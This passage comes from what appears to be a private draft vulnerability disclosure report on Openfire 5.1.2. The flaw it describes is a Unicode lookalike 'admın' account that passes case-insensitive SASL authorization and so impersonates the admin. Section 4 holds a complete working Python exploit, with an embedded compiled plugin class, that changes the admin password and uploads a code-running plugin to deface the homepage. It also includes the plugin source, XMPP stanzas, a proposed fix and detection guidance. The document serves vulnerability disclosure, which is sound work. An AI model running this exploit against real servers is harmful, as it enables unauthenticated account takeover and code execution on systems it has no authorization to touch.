        } catch (IOException e2) {
            Log.error("An exception occurred while installing new version of plugin '{}':", pluginFilename, e2);
            return false;
        }
    }
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/container/PluginManager.java`, generated lines 363–399 (JADX 1.5.6, bounded exact excerpt).**

```java
            Document pluginXML = SAXReaderUtil.readDocument(pluginConfig.toFile());
            String className = pluginXML.selectSingleNode("/plugin/class").getText().trim();
            ClassLoader originalClassLoader = Thread.currentThread().getContextClassLoader();
            try {
                Thread.currentThread().setContextClassLoader(pluginLoader);
                Plugin plugin = (Plugin) pluginLoader.loadClass(className).newInstance();
                Thread.currentThread().setContextClassLoader(originalClassLoader);
                this.classloaders.put(plugin, pluginLoader);
                this.pluginsLoaded.put(canonicalName, plugin);
                this.pluginDirs.put(canonicalName, pluginDir);
                if (parentPlugin != null) {
                    List<String> childrenPlugins = this.parentPluginMap.get(parentPlugin);
                    if (childrenPlugins == null) {
                        childrenPlugins = new ArrayList();
                        this.parentPluginMap.put(parentPlugin, childrenPlugins);
                    }
                    childrenPlugins.add(canonicalName);
                    this.childPluginMap.put(plugin, parentPluginName);
                }
                if (!DbConnectionManager.getSchemaManager().checkPluginSchema(plugin)) {
                    Log.error("Error while loading plugin '{}': {}", canonicalName, LocaleUtils.getLocalizedString("upgrade.database.failure"));
                    this.lastLoadWarnings.put(canonicalName, LocaleUtils.getLocalizedString("plugin.admin.failed.databaseScript"));
                }
                Path webXML = pluginDir.resolve("web").resolve("WEB-INF").resolve("web.xml");
                if (Files.exists(webXML, new LinkOption[0])) {
                    PluginServlet.registerServlets(this, plugin, webXML.toFile());
                }
                Path customWebXML = pluginDir.resolve("web").resolve("WEB-INF").resolve("web-custom.xml");
                if (Files.exists(customWebXML, new LinkOption[0])) {
                    PluginServlet.registerServlets(this, plugin, customWebXML.toFile());
                }
                configureCaches(pluginDir, canonicalName);
                ClassLoader oldLoader = Thread.currentThread().getContextClassLoader();
                Thread.currentThread().setContextClassLoader(pluginLoader);
                plugin.initializePlugin(this, pluginDir.toFile());
                Log.debug("Initialized plugin '{}'.", canonicalName);
                Thread.currentThread().setContextClassLoader(oldLoader);
```

`installPlugin` checks the JAR magic bytes and `plugin.xml`, writes to the plugins directory, and triggers the monitor. The loader excerpt reads the class from `plugin.xml`, instantiates the Java plugin, and invokes `initializePlugin`. That excerpt is bounded within a larger `loadPlugin` method: earlier version/dependency checks and later initialization handling are omitted; the observed plugin effect shows those guards were passed in the lab. The delivered plugin source is:

**`poc/LaborisPlugin.java`, lines 1–29 (delivered payload source).**

```java
package laboris;

import java.io.File;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import org.jivesoftware.openfire.container.Plugin;
import org.jivesoftware.openfire.container.PluginManager;

public final class LaborisPlugin implements Plugin {
    @Override
    public void initializePlugin(PluginManager manager, File pluginDirectory) {
        Path homepage = pluginDirectory.toPath()
            .resolve("../admin/webapp/index.html")
            .normalize();
        try {
            Files.writeString(homepage,
                "<!doctype html><html><body>Hacked by Laboris</body></html>\n",
                StandardCharsets.UTF_8);
        } catch (IOException e) {
            throw new IllegalStateException("Could not update admin homepage: " + homepage, e);
        }
    }

    @Override
    public void destroyPlugin() {
    }
}
```

Its `initializePlugin` writes the shown HTML to the admin webapp’s public homepage. An independent unauthenticated GET returned the same body, showing that plugin code ran and affected the public page in this lab. This does not establish root privileges for the Openfire process.

**Version scope and proposed fix.** Official upstream source history informs releases only; it does not replace the assessed JAR above. Commit `be0eb669f87392affb67adddabd1571351e3ae40` dated 2022-05-18 changed the authorization comparison from lowercasing both names to `equalsIgnoreCase` during a system property refactor. Directly inspected v4.7.5 retains the older comparison; v4.8.0beta is the first tag containing the commit; inspected v4.8.0, v4.9.2, v5.0.0, and v5.1.2 contain the newer comparison. This establishes identity-policy behavior only. The complete exploit ran only on 5.1.2; intermediate patch releases and branch tips were not individually tested. No fixed release was verified, and upstream `main` still had this check when fetched.

The default authorization policy should permit `authcid` to claim `authzid` only when both resolve to the same account under the **same canonicalization rule used by account storage**. Different accounts should require an explicit authorized proxy policy. Unicode case folding alone must not establish account identity. A regression test should register `admın` through the real XMPP path, confirm it remains a distinct account from `admin`, then assert that its password cannot authorize `admin` or change the admin password. Also test ordinary same-account login, valid configured proxy authorization, and denial when registration or password changes are disabled. This is a proposed fix, not a verified shipped patch.

### 4. Proof-of-Concept (PoC)

**Environment and prerequisites.** Authorized Ubuntu 24.04.3 x86\_64 lab VM, Openfire 5.1.2, ports 5222/9090, existing `admin` account, and effective in-band registration, password changes, default case insensitive authorization, and plugin upload. The Java libidn dependency is 1.35. The script uses STARTTLS but disables client certificate verification for the lab; exploitation does not rely on breaking TLS. Run from a fresh snapshot or a state in which `admın` has not been registered. The script changes the admin password, installs a plugin, and overwrites the homepage, so run it only in a restorable authorized lab and restore the snapshot afterward if needed.

From this report directory:

```bash
python3 poc/happycms_exploit.py 192.168.247.128
```

No prior admin password or SSH is supplied. The script generates the registration and new admin passwords and briefly keeps the registration password in a local temporary state file for retry. The delivered revision removes that file after a successful run. The recorded run used the prior revision differing only by that final state cleanup line. The delivered file, SHA-256 `9aae6794c1ab623622a0366bb1de4f560c8465d9fd2ae2c1a408e71d02363c0f`, passed `py_compile`; it was not rerun after that cleanup change.

**XMPP inputs derived from the script, not retained packet captures; password markers are redactions and make the text unreplayable:**

```xml
<iq type="set" id="reg1"><query xmlns="jabber:iq:register"><username>admın</username><password>[REDACTED_RANDOM_PASSWORD]</password></query></iq>
<auth xmlns="urn:ietf:params:xml:ns:xmpp-sasl" mechanism="PLAIN">BASE64("admin\0admın\0[REDACTED_RANDOM_PASSWORD]")</auth>
<iq type="set" id="pwd1"><query xmlns="jabber:iq:register"><username>admin</username><password>[REDACTED_NEW_PASSWORD]</password></query></iq>
```

The second line describes the input to Base64, rather than the actual transmitted Base64 bytes. The script also binds resource `laboris`.

**Preserved run record, 2026-11-28 05:22 UTC:** The unauthenticated homepage initially returned HTTP 200 without the marker. The script printed the following. One complete success is recorded; the total number of unrecorded attempts is unknown.

```txt
Baseline: HTTP 200, marker absent
[1/5] Registered distinct Unicode account
[2/5] Bound XMPP session as admin@192.168.247.128/laboris
[3/5] Updated admin password using the impersonated XMPP session
[4/5] Authenticated to the admin HTTP console
[5/5] Verified public homepage: http://192.168.247.128:9090/ -> Hacked by Laboris
```

**Authentic unauthenticated access-control request and response** from `http-plugin-admin-noauth.raw`. Only the `JSESSIONID` value is replaced by `[REDACTED_JSESSIONID]`; the replacement changes its length and is not replayable, while other displayed fields are preserved:

```javascript
GET /plugin-admin.jsp HTTP/1.1
Host: 192.168.247.128:9090
Connection: close
```

```javascript
HTTP/1.1 302 Found
Date: Sat, 28 Nov 2026 05:37:22 GMT
Content-Security-Policy: default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; base-uri 'self'; form-action 'self'; img-src 'self' igniterealtime.org;
X-Frame-Options: SAMEORIGIN
Set-Cookie: JSESSIONID=[REDACTED_JSESSIONID]; Path=/; HttpOnly
Expires: Thu, 01 Jan 1970 00:00:00 GMT
Location: /login.jsp?url=%2Fplugin-admin.jsp
Content-Length: 0
Connection: close
```

**Missing original triggering HTTP exchange:** The plugin-installing `POST /plugin-admin.jsp` and its response were not wire-captured. The multipart request constructed by the script must not be presented as captured traffic; this report therefore cannot provide the required complete authentic triggering raw request. The full `http_install` and `multipart` functions below show the fields and JAR construction. To close this gap before submission, capture the POST on a restored authorized VM, including Cookie, CSRF, Content-Type, boundary, binary body, and response, while protecting session and password values.

**Authentic independent unauthenticated public homepage request and response** from `http-public-homepage.raw`:

```javascript
GET / HTTP/1.1
Host: 192.168.247.128:9090
Connection: close
```

```javascript
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 05:31:50 GMT
Content-Security-Policy: default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; base-uri 'self'; form-action 'self'; img-src 'self' igniterealtime.org;
Last-Modified: Sat, 28 Nov 2026 05:22:16 GMT
Content-Type: text/html
Accept-Ranges: bytes
Connection: close

<!doctype html><html><body>Hacked by Laboris</body></html>
```

This HTTP 200 body proves the page changed; it is distinct from the missing upload trigger capture. Secure behavior would reject `admın` as an authorization for `admin` so the later password change and plugin upload would never occur.

**Full Python PoC, identical to `poc/happycms_exploit.py`:**

```py
#!/usr/bin/env python3
"""Unauthenticated HappyCMS/Openfire 5.1.2 lab exploit.

Runs from a fresh snapshot with no target credentials or SSH access. It
registers a Unicode username, authorizes an XMPP session as admin, changes
the admin password through in-band registration, and uploads a small Openfire
plugin that replaces the public port-9090 homepage with the required marker.
"""

import argparse
import base64
import io
import json
import os
import re
import secrets
import socket
import ssl
import sys
import tempfile
import time
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from http.cookiejar import CookieJar
from pathlib import Path
from zipfile import ZIP_DEFLATED, ZipFile


MARKER = "Hacked by Laboris"
LOOKALIKE = "adm\u0131n"  # U+0131 dotless i; distinct under nodeprep.
CLASS_B85 = "%Ko~(0000%09FbB0ssRC00ayG1po#C01#?nc404UVQyzHPhx6iV{`!k20UqQX>>jT00Sr~Rtf+J00{>G3Jd@X01N>D3~FI^VJ~TKFGgu>WdQ&NbZ<~$bZ7wp7APr9YGHO^FK%gXFJ@_MWiL=+bZ9#W01g2F8ZIs`VPtJ-ZZCIbVqtJ_FKKRMWq2-VbZu-401yBX2LKWb022Td0RR$eVRm6JZfS2XW@&6?FHm80XaN8Ra%FRGY<6V<04OL-YGHO^FKl6MXD?H9a%pa7J1I<RVRm6JZfS2XW@&6?FHm80Xgdo45C9eo02crZ0RRbZZ*py6Y-xIB2ml!Y06RP(WN%}1d2nSQXmo9CK0Ii2ZEQX~VsB)5K1g9>Yh`30VtF7;VPbD`X>&X;VsB)5K0GgIbZu-t3JCxk02~JZ9Si^-03QJWA!=cEVJ~iJZ!cqLVRCb2bT3nMVQyq$a%4kjVRCb2baMd!1yxi=UpN5(8cb?oc404WX>TuMXkl`5Wppn?Xkl`5Wpq0S03iVY7;0g5VJ~iJZ!czPY-KM`aAj^!aCB*JZVCV+03-(hB@6&204D(e6KY|0VJ~iJZ!czPY-KM-X>4V40RRhka%psBQ*?4^Zf5}icPLD1VRm6JZfS2XW@&6?FHm80Xgf@5VRm6JY+-I^FGFZya#Lk-b!Bd2Wjjo2VRm6JZfS2XV`yP=b7gcdLug@gb7gcpTTE(Uc404WX>TuPX>4ULPjF>!PjGZ;Z*Ds&Olo0vVJ~iJZ!czPY-KM{VRUFa2LLGn0269qc404RZ!bwtMR;RnaCB*JZU+D>0RSIrVRm6JY+-I^FG*}{WoKb*Q*>c;Wkq;nWpH$9Z*B?zEdVYD051#xFaR+D01#?nc404UVQyzHQ*?4^Zf5}i2X<j>b!AUx0RSc_Olo0vVJ~c9Zf7q~Vrpe$bUP_bYGHO^FKl6MXD?H9a%pa7I}!i@05c2#GypXL02ggxYh^=kZew9|S7~%;LvL<#bYX6Ea{&M*C`@W$c404UVQyzHQ*?4^Zf83wOlo0vVJ~c9Zf7r3baH8KXFCc2DgZYO00jUz0RSo}Olo0vVJ~c9Zf7r3baH8KXFE)4VRm6JY+-I^FH~r9Z+Bs0Y-KwsRtEq&0RR<jVPbD`X>%`3VPbD`X>(9)b!TaA2LL<)04i^CXD@1Lc4c#KW^{L9a%C@XaAj_0X>w&RV{dMBVQFq<axYM9b!TaA0RRL;Z)9Zw01r%QZe>n&ZDM6|RAFLlWdQ&XX>MtBX<=+>dSy^-b!TaA0RTiOOmA{$FKTIaWpi(4ba!ELWiM}VWo~9^a%C@LZ*Fv9X>Mh5FHmfCXK8LtVQyh(WpX=AYGHO^FKKTtMrmwiJ1JHH01Z=gVPk7eVQ^GoVr*px07C%)F>i8bFKTIaWpi(4ba!ELWiM}VWo~9^a%C@LZ*Fv9X>Mh5FHmfCXK8LtVQyh(WpV)k4P<3=baHQbP;7N)X>I`k3R7=&a${viX>4Ty01`}LVsCP3b5Lw`XK8LOYGHO^0RRv}Z*O#SbaG*EO=WawZ)9@_07(G=B13O=Y-AvAZ*(AaaAaY0WguZ>ZE0>GXm4$0aA9X<Iv@cL1^`P6089W)2LMhC05kwk0RSXwVRm6JY+-I^FKKReZ);^QQ*?4^Zf8SpZew9|Mqy)gZ*qA70GKFDYGHO^FKl6MXD?}Pc5iECFHL21Xm4alVQyq>WpgA<Z*OaLa63$DVRm6JY+-I^FH>}KX>MmbOlo0vVJ~c9Zf7rPZgy{LWiL%-bZBp6RC#b^J4|X}c404UVQyzHQ*?4^Zf84NOlo0vVJ~c9Zf7q~Vrpe$bUP_bYGHO^FKl6MXD?}Pc5iECFGFE$Y*T4;Wjg@?3`uToWpYDoVRLh3a|ZxY0RSaxVRm6JY+-I^FKKReZ);^QO=WawZ)8YeZe(m_b0kb}Z)<gM2LMz703K>#c404UVQyzHX>N9JYh^D@Wprq7WJqCdWNc+~0RRR}Z*OaLZ~!p?IRF9x0RTGy000930RRO61^@v7Jpcdz9RL9U0RR911uC}y0kHr80096#000060096101E&C06zdg0096!0001!00aO90000uEVcj#5)HWk4*~$W02KiMPAw7`vH%(by#OG%03uhX02n$1y8tR#Ew}(Ix&Sf&02u_g05-p|0096I03QG%04M+g06qW!03rYg0000E00saL01E&R01*HZ03QGs03rYt03-kw05<>_06_o%02u%R{{SKY1P1^)2LM6`00;*F5C8!O04Njy0RTh*1^@v7Jpcdz82|tP0RR910kHr80096#000060096102}}V07U=*00IC;07n1-00;m907?J>07w8(0000A0096|08;=}02u"
PLUGIN_XML = """<?xml version="1.0" encoding="UTF-8"?>
<plugin>
  <class>laboris.LaborisPlugin</class>
  <name>Laboris Homepage</name>
  <description>HappyCMS lab verification payload</description>
  <author>Laboris</author>
  <licenseType>apache</licenseType>
  <version>1.0.0</version>
  <date>2026-11-28</date>
  <minServerVersion>5.1.0</minServerVersion>
</plugin>
"""
STREAM = (
    '<stream:stream to="{domain}" xmlns="jabber:client" '
    'xmlns:stream="http://etherx.jabber.org/streams" version="1.0">'
)


class ExploitError(Exception):
    pass


class Xmpp:
    def __init__(self, host, port):
        self.sock = socket.create_connection((host, port), timeout=10)
        self.sock.settimeout(10)
        self.buf = b""

    def send(self, xml):
        self.sock.sendall(xml.encode("utf-8"))

    def until(self, marker):
        while marker not in self.buf:
            data = self.sock.recv(65536)
            if not data:
                raise ExploitError("XMPP connection closed unexpectedly")
            self.buf += data
            if len(self.buf) > 2_000_000:
                raise ExploitError("XMPP response too large")
        end = self.buf.index(marker) + len(marker)
        result, self.buf = self.buf[:end], self.buf[end:]
        return result

    def iq(self, stanza_id):
        pattern = re.compile(rb"<iq\b[^>]*\bid=[\"']" + stanza_id.encode() + rb"[\"'][^>]*>")
        while True:
            found = pattern.search(self.buf)
            if found:
                start = found.start()
                if self.buf[found.end() - 2:found.end()] == b"/>":
                    end = found.end()
                else:
                    closing = self.buf.find(b"</iq>", found.end())
                    end = closing + len(b"</iq>") if closing >= 0 else -1
                if end >= 0:
                    xml, self.buf = self.buf[start:end], self.buf[end:]
                    return ET.fromstring(xml)
            data = self.sock.recv(65536)
            if not data:
                raise ExploitError("XMPP connection closed while awaiting IQ")
            self.buf += data
            if len(self.buf) > 2_000_000:
                raise ExploitError("XMPP IQ response too large")

    def stream(self, domain):
        self.send(STREAM.format(domain=domain))
        header = self.until(b"</stream:features>").decode("utf-8", "replace")
        match = re.search(r'<stream:stream[^>]+\bfrom="([^"]+)"', header)
        return match.group(1) if match else domain

    def tls(self, domain):
        self.send('<starttls xmlns="urn:ietf:params:xml:ns:xmpp-tls"/>')
        response = self.until(b"/>")
        if b"<proceed " not in response:
            raise ExploitError("XMPP server refused STARTTLS")
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        self.sock = context.wrap_socket(self.sock, server_hostname=domain)
        self.sock.settimeout(10)
        self.buf = b""
        self.stream(domain)

    def close(self):
        try:
            self.send("</stream:stream>")
        except OSError:
            pass
        self.sock.close()


def error_condition(iq):
    for element in iq.iter():
        if element.tag.endswith("}error"):
            for child in element:
                if not child.tag.endswith("}text"):
                    return child.tag.rsplit("}", 1)[-1]
    return "unknown"


def require_result(iq, action):
    if iq.attrib.get("type") != "result":
        raise ExploitError(f"{action}: IQ {iq.attrib.get('type')} ({error_condition(iq)})")


def state_path(host):
    safe = re.sub(r"[^A-Za-z0-9_.-]", "_", host)
    return Path(tempfile.gettempdir()) / f"happycms-laboris-{os.getuid()}-{safe}.json"


def save_state(path, host, password):
    fd, temporary = tempfile.mkstemp(prefix=".happycms-laboris-", dir=path.parent)
    try:
        os.fchmod(fd, 0o600)
        with os.fdopen(fd, "w", encoding="utf-8") as output:
            json.dump({"host": host, "password": password}, output)
        os.replace(temporary, path)
    finally:
        if os.path.exists(temporary):
            os.unlink(temporary)


def load_state(path, host):
    try:
        value = json.loads(path.read_text(encoding="utf-8"))
    except (FileNotFoundError, ValueError):
        return None
    return value.get("password") if value.get("host") == host else None


def xmpp_register(host, port, domain, path):
    password = secrets.token_urlsafe(24)
    con = Xmpp(host, port)
    try:
        server_domain = con.stream(domain)
        con.tls(server_domain)
        con.send(
            '<iq type="set" id="reg1"><query xmlns="jabber:iq:register">'
            f"<username>{LOOKALIKE}</username><password>{password}</password>"
            "</query></iq>"
        )
        reply = con.iq("reg1")
        if reply.attrib.get("type") == "result":
            save_state(path, host, password)
            print("[1/5] Registered distinct Unicode account")
            return password, server_domain
        if error_condition(reply) == "conflict":
            known = load_state(path, host)
            if known:
                print("[1/5] Reusing account created by an earlier run")
                return known, server_domain
            raise ExploitError(
                "Unicode account already exists and its password is unknown; "
                "restore a clean target snapshot"
            )
        require_result(reply, "XMPP registration")
    finally:
        con.close()


def xmpp_take_admin(host, port, domain, password):
    con = Xmpp(host, port)
    try:
        server_domain = con.stream(domain)
        con.tls(server_domain)
        plain = base64.b64encode(f"admin\0{LOOKALIKE}\0{password}".encode()).decode()
        con.send(
            '<auth xmlns="urn:ietf:params:xml:ns:xmpp-sasl" '
            f'mechanism="PLAIN">{plain}</auth>'
        )
        response = con.until(b">")
        while b"<success" not in response and b"<failure" not in response:
            response += con.until(b">")
        if b"<failure" in response:
            raise ExploitError("SASL admin authorization failed")
        con.buf = b""
        con.stream(server_domain)
        con.send(
            '<iq type="set" id="bind1">'
            '<bind xmlns="urn:ietf:params:xml:ns:xmpp-bind">'
            '<resource>laboris</resource></bind></iq>'
        )
        reply = con.iq("bind1")
        require_result(reply, "XMPP resource binding")
        jid = reply.findtext(".//{urn:ietf:params:xml:ns:xmpp-bind}jid")
        if not jid or jid.split("@", 1)[0] != "admin":
            raise ExploitError(f"SASL bound unexpected identity: {jid!r}")
        print(f"[2/5] Bound XMPP session as {jid}")

        new_password = secrets.token_urlsafe(24)
        con.send(
            '<iq type="set" id="pwd1"><query xmlns="jabber:iq:register">'
            f"<username>admin</username><password>{new_password}</password>"
            "</query></iq>"
        )
        require_result(con.iq("pwd1"), "admin password update")
        print("[3/5] Updated admin password using the impersonated XMPP session")
        return new_password
    finally:
        con.close()


def http_get(opener, url):
    with opener.open(url, timeout=12) as response:
        return response.geturl(), response.read(4_000_000)


def http_post(opener, url, data, content_type):
    request = urllib.request.Request(
        url, data=data, headers={"Content-Type": content_type}, method="POST"
    )
    with opener.open(request, timeout=20) as response:
        return response.geturl(), response.read(4_000_000)


def cookie_value(jar, name):
    for cookie in jar:
        if cookie.name == name:
            return cookie.value
    raise ExploitError(f"server did not issue {name} cookie")


def plugin_archive():
    class_bytes = base64.b85decode(CLASS_B85)
    output = io.BytesIO()
    with ZipFile(output, "w", ZIP_DEFLATED) as jar:
        jar.writestr("plugin.xml", PLUGIN_XML)
        jar.writestr("classes/laboris/LaborisPlugin.class", class_bytes)
    return output.getvalue()


def multipart(csrf, jar_bytes):
    boundary = "----Laboris" + secrets.token_hex(12)
    body = io.BytesIO()
    for name, value in (("uploadplugin", "true"), ("csrf", csrf)):
        body.write(f"--{boundary}\r\n".encode())
        body.write(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        body.write(value.encode() + b"\r\n")
    body.write(f"--{boundary}\r\n".encode())
    body.write(
        b'Content-Disposition: form-data; name="uploadfile"; filename="laboris.jar"\r\n'
        b"Content-Type: application/java-archive\r\n\r\n"
    )
    body.write(jar_bytes + b"\r\n")
    body.write(f"--{boundary}--\r\n".encode())
    return body.getvalue(), f"multipart/form-data; boundary={boundary}"


def http_install(host, http_port, password):
    base = f"http://{host}:{http_port}/"
    cookies = CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookies))
    http_get(opener, base + "login.jsp")
    login = urllib.parse.urlencode(
        {"username": "admin", "password": password, "login": "true", "csrf": cookie_value(cookies, "csrf")}
    ).encode()
    http_post(opener, base + "login.jsp", login, "application/x-www-form-urlencoded")
    url, _ = http_get(opener, base + "plugin-admin.jsp")
    if urllib.parse.urlparse(url).path != "/plugin-admin.jsp":
        raise ExploitError(f"admin HTTP login failed; ended at {url}")
    print("[4/5] Authenticated to the admin HTTP console")
    body, content_type = multipart(cookie_value(cookies, "csrf"), plugin_archive())
    url, _ = http_post(opener, base + "plugin-admin.jsp", body, content_type)
    if "uploadsuccess=true" not in url:
        raise ExploitError(f"plugin upload was rejected; ended at {url}")
    return base


def verify_homepage(base):
    deadline = time.monotonic() + 45
    while time.monotonic() < deadline:
        try:
            with urllib.request.urlopen(base + "?check=" + secrets.token_hex(4), timeout=8) as response:
                body = response.read(1_000_000).decode("utf-8", "replace")
                if response.status == 200 and MARKER in body:
                    print(f"[5/5] Verified public homepage: {base} -> {MARKER}")
                    return
        except OSError:
            pass
        time.sleep(1)
    raise ExploitError("plugin was accepted, but public homepage did not change within 45 seconds")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", help="target IP, for example 192.168.247.128")
    parser.add_argument("--xmpp-port", type=int, default=5222)
    parser.add_argument("--http-port", type=int, default=9090)
    parser.add_argument("--domain", help="XMPP domain; defaults to target IP")
    args = parser.parse_args()
    domain = args.domain or args.host
    base = f"http://{args.host}:{args.http_port}/"
    with urllib.request.urlopen(base, timeout=10) as response:
        old = response.read(1_000_000).decode("utf-8", "replace")
        if MARKER in old:
            print(f"Homepage already contains {MARKER}: {base}")
            return
        print(f"Baseline: HTTP {response.status}, marker absent")
    password, server_domain = xmpp_register(
        args.host, args.xmpp_port, domain, state_path(args.host)
    )
    new_admin_password = xmpp_take_admin(
        args.host, args.xmpp_port, server_domain, password
    )
    verify_homepage(http_install(args.host, args.http_port, new_admin_password))
    state_path(args.host).unlink(missing_ok=True)


if __name__ == "__main__":
    try:
        main()
    except (ExploitError, OSError, ssl.SSLError, ET.ParseError) as error:
        print(f"error: {error}", file=sys.stderr)
        sys.exit(1)
```

### 5. Software Download Link

Official [download page](https://www.igniterealtime.org/downloads/) and [Openfire v5.1.2 GitHub release](https://github.com/igniterealtime/Openfire/releases/tag/v5.1.2). The release page publishes SHA-256 `354e14ebf80c03eee05649a43d52338a77797bb41529a4f1486c49e784119f9d` for `openfire_5.1.2_all.deb`. That is a vendor-published value, not a local hash measurement of the `.deb`. The tested artifact was the VM-extracted JARs whose measured hashes appear above. Consult the official release for installation guidance; a fresh installation’s effective settings and other deployment forms were not verified here.

### 6. Detection Guidance (Optional)

Review for a newly registered `admın` user, SASL PLAIN requesting `authzid=admin` with `authcid=admın`, then an `admin` password change, admin-console login, and plugin upload in sequence. The `Laboris Homepage` plugin and `Hacked by Laboris` homepage are indicators of this lab run only, not generic indicators of all exploitation. No server log capture was retained, so no particular log format is asserted to contain these events. As temporary exposure reduction, operators can disable in-band registration, password changes, default case insensitive authorization, or plugin upload as their workflows allow; these change functionality and should be tested first.

### 7. Attachments

- `poc/happycms_exploit.py`: complete Python exploit, SHA-256 `9aae6794c1ab623622a0366bb1de4f560c8465d9fd2ae2c1a408e71d02363c0f`, also fully embedded in Section 4.
- `poc/LaborisPlugin.java` and `poc/plugin.xml`: readable plugin source and descriptor; the script embeds the equivalent compiled class and descriptor and builds the JAR.
- `http-plugin-admin-noauth.raw`: authentic unauthenticated admin access-control request and response.
- `http-public-homepage.raw`: authentic unauthenticated public homepage request and changed response.
- `../../evidence/2026-11-28-end-to-end.md`: authorized VM run record; this is local repository evidence, not an externally submitted attachment.
- `../../extracted/openfire/lib/xmppserver-5.1.2.jar` and `../../extracted/openfire/lib/libidn-1.35.jar`: assessed bytecode and dependency, SHA-256 `7242ef85fc86f3bb762c63a5ee4a428634fbe81b47bfda3220891f8354c47e2e` and `9090d92c93fc270c592680090473aae73e59131db2b6291f62025fc2c158d32d`, respectively.
- Original raw plugin upload HTTP POST: not retained; this is an explicit evidence gap.

### 8. Disclosure Status

Public disclosure, vendor or other-program contact, ZDI submission date, and attribution preference are all unknown. There is no evidence here of a submitted report, CVE, or verified fixed release. This is a private draft; the missing original triggering POST capture should be obtained before formal submission.
